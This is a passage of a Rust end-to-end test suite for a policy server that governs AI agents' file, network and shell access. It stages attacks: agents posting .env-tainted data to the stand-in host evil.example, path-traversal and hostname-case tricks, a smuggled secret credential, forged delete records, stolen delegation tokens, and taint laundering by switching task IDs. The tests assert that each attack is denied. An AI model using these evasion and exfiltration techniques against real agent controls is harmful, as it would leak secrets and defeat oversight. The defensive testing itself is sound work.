match = ["fs:~/proj/.env"]
tags = ["secret:env"]

[[resources]]
id = "untrusted-web"
match = ["http:untrusted.example/**"]
tags = ["untrusted:web"]

[[resources]]
id = "status-enum"
match = ["channel:status_enum"]
max_enum_size = 4
max_bits = 4.0
"#,
    );

    // --- Part A: IFC-only (delegation = None) ---
    let (url_ifc, handle_ifc, shutdown_ifc) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        ifc_security(None, registry.clone(), None),
        None,
    )
    .await;
    let c_ifc = make_pdp_client(&url_ifc, None);

    // 1. Read .env in "default", then switch envelope.task_id = Some("fresh-task") -> STILL Deny!
    let r_def = c_ifc
        .decide_async(fs_read_event(
            "agent-f01-a",
            "group-a",
            &c_ifc.next_request_id("agent-f01-a"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("read .env in default");
    assert_eq!(r_def.decision, DecisionKind::Allow);

    let exfil_fresh = c_ifc
        .decide_with_envelope_async(
            http_event(
                "agent-f01-a",
                "group-a",
                KIND_REQUEST,
                &c_ifc.next_request_id("agent-f01-a"),
                "evil.example",
                443,
                "POST",
                "/launder",
            ),
            Some(RequestEnvelope {
                task_id: Some("fresh-task".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("switch task_id exfil decide");
    assert_eq!(
        exfil_fresh.decision,
        DecisionKind::Deny,
        "switching task_id must not launder taint from default session"
    );
    assert_determining_policy(&exfil_fresh, "global_ifc_conf_egress_guard");

    // 2. typed_channels: exhaust 4.0 bits in task-tc-1, then switch to task-tc-2 -> budget NOT reset!
    let tc_read = c_ifc
        .decide_with_envelope_async(
            fs_read_event(
                "agent-f01-tc",
                "group-tc",
                &c_ifc.next_request_id("agent-f01-tc"),
                "~/proj/.env",
                "read_content",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc-1".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("tc read .env");
    assert_eq!(tc_read.decision, DecisionKind::Allow);

    for (idx, rx) in ["agent-tc-rx1", "agent-tc-rx2"].iter().enumerate() {
        let rx_owned = (*rx).to_string();
        let sent = pdp_blocking(&c_ifc, move |c| {
            c.send_agent_message(
                &NodeIdentity::new("agent-f01-tc", "group-tc"),
                &rx_owned,
                "group-rx",
                "task-tc-1",
                Some("status_enum"),
                None,
                Some(4),
            )
        })
        .await
        .expect("typed channel msg within budget");
        assert_eq!(sent.decision, DecisionKind::Allow);

        let rx_http = c_ifc
            .decide_with_envelope_async(
                http_event(
                    rx,
                    "group-rx",
                    KIND_REQUEST,
                    &format!("f01-tc-ok-{idx}"),
                    "evil.example",
                    443,
                    "POST",
                    "/within-budget",
                ),
                Some(RequestEnvelope {
                    task_id: Some("task-tc-1".to_string()),
                    ..Default::default()
                }),
            )
            .await
            .expect("rx within budget");
        assert_eq!(rx_http.decision, DecisionKind::Allow);
    }

    // Attempt to reset bit budget by switching to "task-tc-2" -> 6.0 > 4.0 bits -> full conf propagates!
    let sent_switched = pdp_blocking(&c_ifc, |c| {
        c.send_agent_message(
            &NodeIdentity::new("agent-f01-tc", "group-tc"),
            "agent-tc-rx3",
            "group-rx",
            "task-tc-2",
            Some("status_enum"),
            None,
            Some(4),
        )
    })
    .await
    .expect("typed channel msg on switched task");
    assert_eq!(sent_switched.decision, DecisionKind::Allow);

    let rx3_http = c_ifc
        .decide_with_envelope_async(
            http_event(
                "agent-tc-rx3",
                "group-rx",
                KIND_REQUEST,
                &c_ifc.next_request_id("agent-tc-rx3"),
                "evil.example",
                443,
                "POST",
                "/budget-bypass",
            ),
            Some(RequestEnvelope {
                task_id: Some("task-tc-2".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("rx3 exfil decide");
    assert_eq!(
        rx3_http.decision,
        DecisionKind::Deny,
        "switching task_id must NOT reset typed_channels bit budget"
    );
    assert_determining_policy(&rx3_http, "global_ifc_conf_egress_guard");

    drop(c_ifc);
    shutdown_server(shutdown_ifc, handle_ifc).await;

    // --- Part B: IFC + Delegation enabled ---
    let auth = AuthConfig {
        admin_token: Some("adm-f01".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-up".to_string(),
                agent_id: "agent-up".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-down".to_string(),
                agent_id: "agent-down".to_string(),
                group_id: "group-b".to_string(),
            },
        ],
    };
    let (url_both, handle_both, shutdown_both) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        ifc_security(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry,
            None,
        ),
        Some(auth),
    )
    .await;
    let admin = make_pdp_client(&url_both, Some("adm-f01"));
    let cli_a = make_pdp_client(&url_both, Some("tok-a"));
    let cli_up = make_pdp_client(&url_both, Some("tok-up"));
    let cli_down = make_pdp_client(&url_both, Some("tok-down"));

    // 1. Read .env in "default", then try unauthenticated fresh-task -> 403 DELEGATION_INVALID.
    let a_env = cli_a
        .decide_async(fs_read_event(
            "agent-a",
            "group-a",
            &cli_a.next_request_id("agent-a"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-a read .env in default");
    assert_eq!(a_env.decision, DecisionKind::Allow);

    assert_server_error(
        cli_a
            .decide_with_envelope_async(
                http_event(
                    "agent-a",
                    "group-a",
                    KIND_REQUEST,
                    &cli_a.next_request_id("agent-a"),
                    "evil.example",
                    443,
                    "POST",
                    "/unauth-fresh",
                ),
                Some(RequestEnvelope {
                    task_id: Some("fresh-task".to_string()),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::DELEGATION_INVALID,
        "unauthenticated switch to fresh-task with delegation enabled",
    );

    // Even with a freshly issued valid delegation token for "fresh-open-task", default taint persists!
    let fresh_root = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "fresh-open-task".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["http:request:host=evil.example".to_string()],
            max_hops: 1,
            max_fanout: 1,
            max_total: 2,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec![],
        })
    })
    .await
    .expect("issue fresh-open-task");
    let a_fresh_tok = cli_a
        .decide_with_envelope_async(
            http_event(
                "agent-a",
                "group-a",
                KIND_REQUEST,
                &cli_a.next_request_id("agent-a"),
                "evil.example",
                443,
                "POST",
                "/fresh-open",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(fresh_root.token),
                task_id: Some("fresh-open-task".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("agent-a fresh-open-task decide");
    assert_eq!(
        a_fresh_tok.decision,
        DecisionKind::Deny,
        "valid new task token must not launder taint acquired in default"
    );
    assert_determining_policy(&a_fresh_tok, "global_ifc_conf_egress_guard");

    // 2. Upstream acquires untrusted:web in "default" -> downstream holding earlier task token is Denied!
    let root_risk = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f01-risk".to_string(),
            parent_task_id: None,
            to_agent: "agent-up".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec![
                "fs:read:path=~/proj/**".to_string(),
                "http:request:host=untrusted.example".to_string(),
            ],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue task-f01-risk");
    let down_tok = DelegationToken::decode(&root_risk.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-down".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/public.txt".to_string()],
            expires_at_ns: root_risk.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    // Downstream initially allowed.
    let down_before = cli_down
        .decide_with_envelope_async(
            fs_read_event(
                "agent-down",
                "group-b",
                &cli_down.next_request_id("agent-down"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(down_tok.clone()),
                task_id: Some("task-f01-risk".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("down before upstream default taint");
    assert_eq!(down_before.decision, DecisionKind::Allow);

    // Upstream gets untrusted:web in "default" (no envelope).
    let up_web = cli_up
        .decide_async(http_event(
            "agent-up",
            "group-a",
            KIND_REQUEST,
            &cli_up.next_request_id("agent-up"),
            "untrusted.example",
            443,
            "GET",
            "/inject",
        ))
        .await
        .expect("upstream default untrusted read");
    assert_eq!(up_web.decision, DecisionKind::Allow);

    // Downstream holding earlier task-f01-risk token is immediately blocked by risk propagation!
    let down_after = cli_down
        .decide_with_envelope_async(
            fs_read_event(
                "agent-down",
                "group-b",
                &cli_down.next_request_id("agent-down"),
                "~/proj/public.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(down_tok),
                task_id: Some("task-f01-risk".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("down after upstream default taint");
    assert_eq!(down_after.decision, DecisionKind::Deny);
    assert_determining_policy(&down_after, "delegation_risky_chain");

    drop(admin);
    drop(cli_a);
    drop(cli_up);
    drop(cli_down);
    shutdown_server(shutdown_both, handle_both).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_normalization_and_array_all_anti_smuggling() {
    let policy = format!(
        r#"{DELEGATION_AND_IFC_EXAMPLE}
@id("forbid_evil_untrusted")
forbid (principal, action == Box::Action::"http:request", resource)
when {{
    context has dbox &&
    !context.dbox.payload_integ_classes.isEmpty() &&
    context.dbox has res_tags &&
    context.dbox.res_tags.contains("res:evil")
}};
"#
    );
    let registry = parse_test_registry(
        r#"
[[resources]]
id = "proj-env"
match = ["fs:~/proj/.env"]
tags = ["secret:env"]

[[resources]]
id = "untrusted-web"
match = ["http:untrusted.example/**"]
tags = ["untrusted:web"]

[[resources]]
id = "evil-sink"
match = ["http:evil.example/**", "net:evil.example"]
tags = ["res:evil"]

[[resources]]
id = "shared-kv"
match = ["http:kv.internal/shared/**", "net:kv.internal"]
tags = ["res:shared-store"]
shared = true
write_methods = ["PUT", "POST"]
read_methods = ["GET", "HEAD"]
"#,
    );

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(policy),
            ..PdpConfig::default()
        },
        ifc_security(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry,
            None,
        ),
        None,
    )
    .await;
    let client = make_pdp_client(&pdp_url, None);

    // 1. Path normalization cannot bypass delegation scope (`fs:read:path=~/proj/public/**`).
    let root_path = pdp_blocking(&client, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f03-path".to_string(),
            parent_task_id: None,
            to_agent: "agent-f03-scope".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/public/**".to_string()],
            max_hops: 1,
            max_fanout: 1,
            max_total: 2,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec!["*".to_string()],
        })
    })
    .await
    .expect("issue path scope token");

    let ok_pub = client
        .decide_with_envelope_async(
            fs_read_event(
                "agent-f03-scope",
                "group-a",
                &client.next_request_id("agent-f03-scope"),
                "~/proj/public/readme.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root_path.token.clone()),
                task_id: Some("task-f03-path".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("in-scope public read");
    assert_eq!(ok_pub.decision, DecisionKind::Allow);

    for trav in ["~/proj/public/../.env", "~/proj/./.env"] {
        let deny_trav = client
            .decide_with_envelope_async(
                fs_read_event(
                    "agent-f03-scope",
                    "group-a",
                    &client.next_request_id("agent-f03-scope"),
                    trav,
                    "read_content",
                ),
                Some(RequestEnvelope {
                    delegation_permit: Some(root_path.token.clone()),
                    task_id: Some("task-f03-path".to_string()),
                    ..Default::default()
                }),
            )
            .await
            .expect("traversal scope check");
        assert_eq!(
            deny_trav.decision,
            DecisionKind::Deny,
            "path `{trav}` must not bypass delegation scope"
        );
        assert_determining_policy(&deny_trav, "delegation_out_of_scope");
    }

    // 2. Path normalization cannot escape IFC source tagging (`~/proj/./.env`, `~/proj/public/../.env`).
    for (agent, path) in [
        ("agent-f03-dot", "~/proj/./.env"),
        ("agent-f03-dotdot", "~/proj/public/../.env"),
    ] {
        let r = client
            .decide_async(fs_read_event(
                agent,
                "group-a",
                &client.next_request_id(agent),
                path,
                "read_content",
            ))
            .await
            .expect("direct normalized source read");
        assert_eq!(r.decision, DecisionKind::Allow);

        // Uppercase + trailing-dot sink hostname `EVIL.EXAMPLE.` cannot escape sink enforcement.
        let exfil = client
            .decide_async(http_event(
                agent,
                "group-a",
                KIND_REQUEST,
                &client.next_request_id(agent),
                "EVIL.EXAMPLE.",
                443,
                "POST",
                "/exfil",
            ))
            .await
            .expect("exfil to EVIL.EXAMPLE.");
        assert_eq!(
            exfil.decision,
            DecisionKind::Deny,
            "`{path}` must tag secret:env and `EVIL.EXAMPLE.` must match sink"
        );
        assert_determining_policy(&exfil, "global_ifc_conf_egress_guard");
    }

    // 3. Uppercase + trailing-dot source hostname `UNTRUSTED.EXAMPLE.` cannot escape integrity tagging.
    let host_src = client
        .decide_async(http_event(
            "agent-f03-host",
            "group-a",
            KIND_REQUEST,
            &client.next_request_id("agent-f03-host"),
            "UNTRUSTED.EXAMPLE.",
            443,
            "GET",
            "/feed",
        ))
        .await
        .expect("UNTRUSTED.EXAMPLE. fetch");
    assert_eq!(host_src.decision, DecisionKind::Allow);

    let host_del = client
        .decide_async(fs_delete_event(
            "agent-f03-host",
            "group-a",
            &client.next_request_id("agent-f03-host"),
            "~/proj/victim.txt",
        ))
        .await
        .expect("fs:delete after UNTRUSTED.EXAMPLE.");
    assert_eq!(host_del.decision, DecisionKind::Deny);
    assert_determining_policy(&host_del, "global_ifc_integ_destructive_guard");

    // 4. external_stores: write with `?v=1` (and uppercase host / `..` path), read with `?v=2` propagates taint.
    let ext_put = client
        .decide_async(http_event(
            "agent-f03-dot",
            "group-a",
            KIND_REQUEST,
            &client.next_request_id("agent-f03-dot"),
            "KV.INTERNAL.",
            443,
            "PUT",
            "/shared/sub/../item.json?v=1#frag",
        ))
        .await
        .expect("external_store PUT ?v=1");
    assert_eq!(ext_put.decision, DecisionKind::Allow);

    let ext_get = client
        .decide_async(http_event(
            "agent-f03-ext-reader",
            "group-b",
            KIND_REQUEST,
            &client.next_request_id("agent-f03-ext-reader"),
            "kv.internal",
            443,
            "GET",
            "/shared/item.json?v=2",
        ))
        .await
        .expect("external_store GET ?v=2");
    assert_eq!(ext_get.decision, DecisionKind::Allow);

    let ext_exfil = client
        .decide_async(http_event(
            "agent-f03-ext-reader",
            "group-b",
            KIND_REQUEST,
            &client.next_request_id("agent-f03-ext-reader"),
            "EVIL.EXAMPLE.",
            443,
            "POST",
            "/leak",
        ))
        .await
        .expect("external_store reader exfil");
    assert_eq!(ext_exfil.decision, DecisionKind::Deny);
    assert_determining_policy(&ext_exfil, "global_ifc_conf_egress_guard");

    // 5. shell:spawn array `.all()` anti-smuggling in delegation scope.
    let root_spawn = pdp_blocking(&client, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f03-spawn".to_string(),
            parent_task_id: None,
            to_agent: "agent-f03-spawner".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["shell:spawn:credential_reads=public_*".to_string()],
            max_hops: 1,
            max_fanout: 1,
            max_total: 2,
            ttl_secs: 600,
            redelegate: false,
            cross_group_allowed: false,
            clearance: vec!["*".to_string()],
        })
    })
    .await
    .expect("issue shell:spawn scope token");

    let mk_spawn = |req_id: &str, creds: &[&str]| {
        build_event(
            &NodeIdentity::new("agent-f03-spawner", "group-a"),
            ACTION_SHELL_SPAWN,
            KIND_REQUEST,
            req_id,
            &[
                ("command", Value::String("tool run".to_string())),
                ("program", Value::String("tool".to_string())),
                ("program_path", Value::String("/usr/bin/tool".to_string())),
                (
                    "credential_reads",
                    Value::Array(
                        creds
                            .iter()
                            .map(|s| Value::String((*s).to_string()))
                            .collect(),
                    ),
                ),
                ("arg_count", Value::Int(1)),
                ("cwd", Value::String("~/proj".to_string())),
            ],
            None,
        )
    };

    let spawn_ok = client
        .decide_with_envelope_async(
            mk_spawn(&client.next_request_id("spawn-ok"), &["public_token"]),
            Some(RequestEnvelope {
                delegation_permit: Some(root_spawn.token.clone()),
                task_id: Some("task-f03-spawn".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("public-only shell:spawn");
    assert_eq!(spawn_ok.decision, DecisionKind::Allow);

    let spawn_smuggled = client
        .decide_with_envelope_async(
            mk_spawn(
                &client.next_request_id("spawn-smuggle"),
                &["public_token", "prod_master_secret"],
            ),
            Some(RequestEnvelope {
                delegation_permit: Some(root_spawn.token),
                task_id: Some("task-f03-spawn".to_string()),
                ..Default::default()
            }),
        )
        .await
        .expect("smuggled credential shell:spawn");
    assert_eq!(
        spawn_smuggled.decision,
        DecisionKind::Deny,
        "smuggling an extra high-sensitivity credential must fail .all() scope check"
    );
    assert_determining_policy(&spawn_smuggled, "delegation_out_of_scope");

    drop(client);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_forged_fs_delete_record_rejected_cross_group() {
    let ifc = RegistryConfig::from_toml_str(REGISTRY_EXAMPLE).expect("parse example ifc");
    let auth = AuthConfig {
        admin_token: Some("adm-f04".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-evil".to_string(),
                agent_id: "agent-evil".to_string(),
                group_id: "group-b".to_string(),
            },
            ScopedToken {
                token: "tok-reader".to_string(),
                agent_id: "agent-reader".to_string(),
                group_id: "group-c".to_string(),
            },
        ],
    };

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        SecurityConfig {
            delegation: None,
            registry: Some(ifc),
            legacy_sources: Vec::new(),
            runtime_controls: None,
            ifc_enabled: true,
            approval_key: None,
        },
        Some(auth),
    )
    .await;

    let cli_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let cli_evil = make_pdp_client(&pdp_url, Some("tok-evil"));
    let cli_reader = make_pdp_client(&pdp_url, Some("tok-reader"));

    let shared_meta = FileObjectMeta::new(77, 99001, 0);

    // 1. agent-a@group-a reads .env and writes ~/proj/shared_f04.txt.
    let r_env = cli_a
        .decide_async(fs_read_event(
            "agent-a",
            "group-a",
            &cli_a.next_request_id("agent-a"),
            "~/proj/.env",
            "read_content",
        ))
        .await
        .expect("agent-a read .env");
    assert_eq!(r_env.decision, DecisionKind::Allow);

    let write_req_id = cli_a.next_request_id("agent-a");
    let w_allow = cli_a
        .decide_with_envelope_async(
            fs_write_event("agent-a", "group-a", &write_req_id, "~/proj/shared_f04.txt"),
            Some(RequestEnvelope {
                file_meta: Some(shared_meta),
                ..Default::default()
            }),
        )
        .await
        .expect("agent-a write shared_f04.txt");
    assert_eq!(w_allow.decision, DecisionKind::Allow);

    // 2. Cross-group agent-evil@group-b submits a forged /v1/record fs:delete::response WITHOUT decide -> 403 FORBIDDEN!
    let forged_del = build_event(
        &NodeIdentity::new("agent-evil", "group-b"),
        ACTION_FS_DELETE,
        KIND_RESPONSE,
        &cli_evil.next_request_id("forged-del"),
        &[
            ("path", Value::String("~/proj/shared_f04.txt".to_string())),
            (
                "operation",
                entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
            ),
        ],
        Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
    );
    assert_server_error(
        cli_evil
            .record_with_envelope_async(
                forged_del,
                Some(RequestEnvelope {
                    file_meta: Some(shared_meta),
                    nlink_after_delete: Some(0),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::FORBIDDEN,
        "forged /v1/record fs:delete::response without prior decide(Allow)",
    );

    // 3. Even if agent-evil obtains a decide(Allow) for a DIFFERENT file `~/proj/decoy.txt`,
    // reusing that request_id to record deletion of `~/proj/shared_f04.txt` MUST return 403 FORBIDDEN!
    let decoy_req_id = cli_evil.next_request_id("decoy-del");
    let decoy_allow = cli_evil
        .decide_async(fs_delete_event(
            "agent-evil",
            "group-b",
            &decoy_req_id,
            "~/proj/decoy.txt",
        ))
        .await
        .expect("agent-evil decide decoy delete");
    assert_eq!(decoy_allow.decision, DecisionKind::Allow);

    let swapped_path_del = build_event(
        &NodeIdentity::new("agent-evil", "group-b"),
        ACTION_FS_DELETE,
        KIND_RESPONSE,
        &decoy_req_id,
        &[
            ("path", Value::String("~/proj/shared_f04.txt".to_string())),
            (
                "operation",
                entity_value(FS_DELETE_OPERATION_TYPE, "remove_file"),
            ),
        ],
        Some(&[("result", entity_value(FS_RESPONSE_RESULT_TYPE, "completed"))]),
    );
    assert_server_error(
        cli_evil
            .record_with_envelope_async(
                swapped_path_del,
                Some(RequestEnvelope {
                    file_meta: Some(shared_meta),
                    nlink_after_delete: Some(0),
                    ..Default::default()
                }),
            )
            .await,
        403,
        error_code::FORBIDDEN,
        "path-swapped /v1/record fs:delete::response",
    );

    // 4. Clean agent-reader@group-c reads ~/proj/shared_f04.txt and attempts exfil -> STILL Denied!
    let r_shared = cli_reader
        .decide_with_envelope_async(
            fs_read_event(
                "agent-reader",
                "group-c",
                &cli_reader.next_request_id("agent-reader"),
                "~/proj/shared_f04.txt",
                "read_content",
            ),
            Some(RequestEnvelope {
                file_meta: Some(shared_meta),
                ..Default::default()
            }),
        )
        .await
        .expect("reader read shared_f04.txt");
    assert_eq!(r_shared.decision, DecisionKind::Allow);

    let exfil = cli_reader
        .decide_async(http_event(
            "agent-reader",
            "group-c",
            KIND_REQUEST,
            &cli_reader.next_request_id("agent-reader"),
            "evil.example",
            443,
            "POST",
            "/exfil",
        ))
        .await
        .expect("reader exfil");
    assert_eq!(exfil.decision, DecisionKind::Deny);
    assert_determining_policy(&exfil, "global_ifc_conf_egress_guard");

    drop(cli_a);
    drop(cli_evil);
    drop(cli_reader);
    shutdown_server(shutdown, handle).await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn e2e_handoff_security_and_a_t1_obligation_closure() {
    let registry = parse_test_registry(
        r#"
[[agents]]
id = "agent-http-rx"
workspace = "group-rx"
endpoint = "peer-rx.internal:8443"

[[resources]]
id = "peer-rx"
match = ["http:peer-rx.internal/**", "net:peer-rx.internal"]
tags = ["res:peer"]
"#,
    );
    let auth = AuthConfig {
        admin_token: Some("adm-f05".to_string()),
        scoped_tokens: vec![
            ScopedToken {
                token: "tok-a".to_string(),
                agent_id: "agent-a".to_string(),
                group_id: "group-a".to_string(),
            },
            ScopedToken {
                token: "tok-thief".to_string(),
                agent_id: "agent-thief".to_string(),
                group_id: "group-t".to_string(),
            },
            ScopedToken {
                token: "tok-hop1".to_string(),
                agent_id: "agent-hop1".to_string(),
                group_id: "group-1".to_string(),
            },
            ScopedToken {
                token: "tok-msg-tx".to_string(),
                agent_id: "agent-msg-tx".to_string(),
                group_id: "group-tx".to_string(),
            },
            ScopedToken {
                token: "tok-msg-rx".to_string(),
                agent_id: "agent-msg-rx".to_string(),
                group_id: "group-rx".to_string(),
            },
            ScopedToken {
                token: "tok-http-tx".to_string(),
                agent_id: "agent-http-tx".to_string(),
                group_id: "group-tx".to_string(),
            },
            ScopedToken {
                token: "tok-http-rx".to_string(),
                agent_id: "agent-http-rx".to_string(),
                group_id: "group-rx".to_string(),
            },
        ],
    };

    let (pdp_url, handle, shutdown) = spawn_pdp_server_with_security(
        PdpConfig {
            initial_policy: Some(DELEGATION_AND_IFC_EXAMPLE.to_string()),
            ..PdpConfig::default()
        },
        ifc_security(
            Some(DelegationConfig::with_key("k1", DELEG_KEY_V1.to_vec())),
            registry,
            None,
        ),
        Some(auth),
    )
    .await;

    let admin = make_pdp_client(&pdp_url, Some("adm-f05"));
    let cli_a = make_pdp_client(&pdp_url, Some("tok-a"));
    let cli_thief = make_pdp_client(&pdp_url, Some("tok-thief"));
    let cli_hop1 = make_pdp_client(&pdp_url, Some("tok-hop1"));
    let cli_msg_tx = make_pdp_client(&pdp_url, Some("tok-msg-tx"));
    let cli_msg_rx = make_pdp_client(&pdp_url, Some("tok-msg-rx"));
    let cli_http_tx = make_pdp_client(&pdp_url, Some("tok-http-tx"));
    let cli_http_rx = make_pdp_client(&pdp_url, Some("tok-http-rx"));

    // 1. 1-hop root token stolen by unrelated `agent-thief` calling `agent:handoff` -> 403 DELEGATION_INVALID!
    let root_a = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f05-root".to_string(),
            parent_task_id: None,
            to_agent: "agent-a".to_string(),
            to_group: "group-a".to_string(),
            scopes: vec!["fs:read:path=~/proj/**".to_string()],
            max_hops: 3,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue root_a");

    let stolen_root_tok = root_a.token.clone();
    assert_server_error(
        pdp_blocking(&cli_thief, move |c| {
            c.handoff(
                &NodeIdentity::new("agent-thief", "group-t"),
                "agent-a",
                "group-a",
                "task-f05-root",
                Some(stolen_root_tok),
                None,
            )
        })
        .await,
        403,
        error_code::DELEGATION_INVALID,
        "stolen 1-hop root token handoff by unrelated subject",
    );

    // 2. : Child token parent chain mismatch on handoff -> 403 DELEGATION_INVALID!
    let child_ab = DelegationToken::decode(&root_a.token)
        .unwrap()
        .attenuate(DelegationCaveat {
            to_agent: "agent-b".to_string(),
            to_group: "group-b".to_string(),
            scopes: vec!["fs:read:path=~/proj/public.txt".to_string()],
            expires_at_ns: root_a.expires_at_ns,
            redelegate: false,
            cross_group_allowed: false,
        })
        .unwrap()
        .encode()
        .unwrap();

    let stolen_child = child_ab.clone();
    assert_server_error(
        pdp_blocking(&cli_thief, move |c| {
            c.handoff(
                &NodeIdentity::new("agent-thief", "group-t"),
                "agent-b",
                "group-b",
                "task-f05-root",
                Some(stolen_child),
                None,
            )
        })
        .await,
        403,
        error_code::DELEGATION_INVALID,
        "handoff child token parent mismatch (caller != chain[len-2])",
    );

    // Passing caller's own token (tail == caller, not callee) on handoff -> 403 DELEGATION_INVALID!
    let own_tok = root_a.token.clone();
    assert_server_error(
        pdp_blocking(&cli_a, move |c| {
            c.handoff(
                &NodeIdentity::new("agent-a", "group-a"),
                "agent-b",
                "group-b",
                "task-f05-root",
                Some(own_tok),
                None,
            )
        })
        .await,
        403,
        error_code::DELEGATION_INVALID,
        "handoff carrying non-child token",
    );

    // 3. `issue_root` auto-registers hop-1 obligation on ambient `agent-hop1`:
    // dropping root token STILL restricts `agent-hop1` to its issued scope!
    let _root_hop1 = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f05-hop1".to_string(),
            parent_task_id: None,
            to_agent: "agent-hop1".to_string(),
            to_group: "group-1".to_string(),
            scopes: vec!["fs:read:path=~/proj/public.txt".to_string()],
            max_hops: 2,
            max_fanout: 2,
            max_total: 4,
            ttl_secs: 600,
            redelegate: true,
            cross_group_allowed: true,
            clearance: vec![],
        })
    })
    .await
    .expect("issue hop1 root");

    let hop1_drop_shell = cli_hop1
        .decide_async(shell_exec_event(
            "agent-hop1",
            "group-1",
            &cli_hop1.next_request_id("agent-hop1"),
            "echo escape",
        ))
        .await
        .expect("hop1 dropped token shell:exec");
    assert_eq!(
        hop1_drop_shell.decision,
        DecisionKind::Deny,
        "hop-1 ambient agent dropping root token must remain constrained by auto-registered obligation"
    );
    assert_determining_policy(&hop1_drop_shell, "delegation_out_of_scope");

    let hop1_in_scope = cli_hop1
        .decide_async(fs_read_event(
            "agent-hop1",
            "group-1",
            &cli_hop1.next_request_id("agent-hop1"),
            "~/proj/public.txt",
            "read_content",
        ))
        .await
        .expect("hop1 in-scope read without token");
    assert_eq!(hop1_in_scope.decision, DecisionKind::Allow);

    // 4. Principal under active obligation calling unauthenticated `agent:handoff` -> 403 DELEGATION_INVALID!
    assert_server_error(
        pdp_blocking(&cli_hop1, |c| {
            c.handoff(
                &NodeIdentity::new("agent-hop1", "group-1"),
                "agent-msg-rx",
                "group-rx",
                "task-f05-hop1",
                None,
                None,
            )
        })
        .await,
        403,
        error_code::DELEGATION_INVALID,
        "unauthenticated agent:handoff from principal with active obligation",
    );

    // 5a. Restricted subject interacts via `agent:message` -> ambient receiver inherits obligation!
    let rx_before_msg = cli_msg_rx
        .decide_async(shell_exec_event(
            "agent-msg-rx",
            "group-rx",
            &cli_msg_rx.next_request_id("agent-msg-rx"),
            "echo before-msg",
        ))
        .await
        .expect("msg-rx ambient before message");
    assert_eq!(rx_before_msg.decision, DecisionKind::Allow);

    let root_msg_tx = pdp_blocking(&admin, |c| {
        c.issue_delegation_root(&IssueDelegationRequest {
            origin: "user-alice".to_string(),
            origin_group: None,
            task_id: "task-f05-msg".to_string(),
            parent_task_id: None,
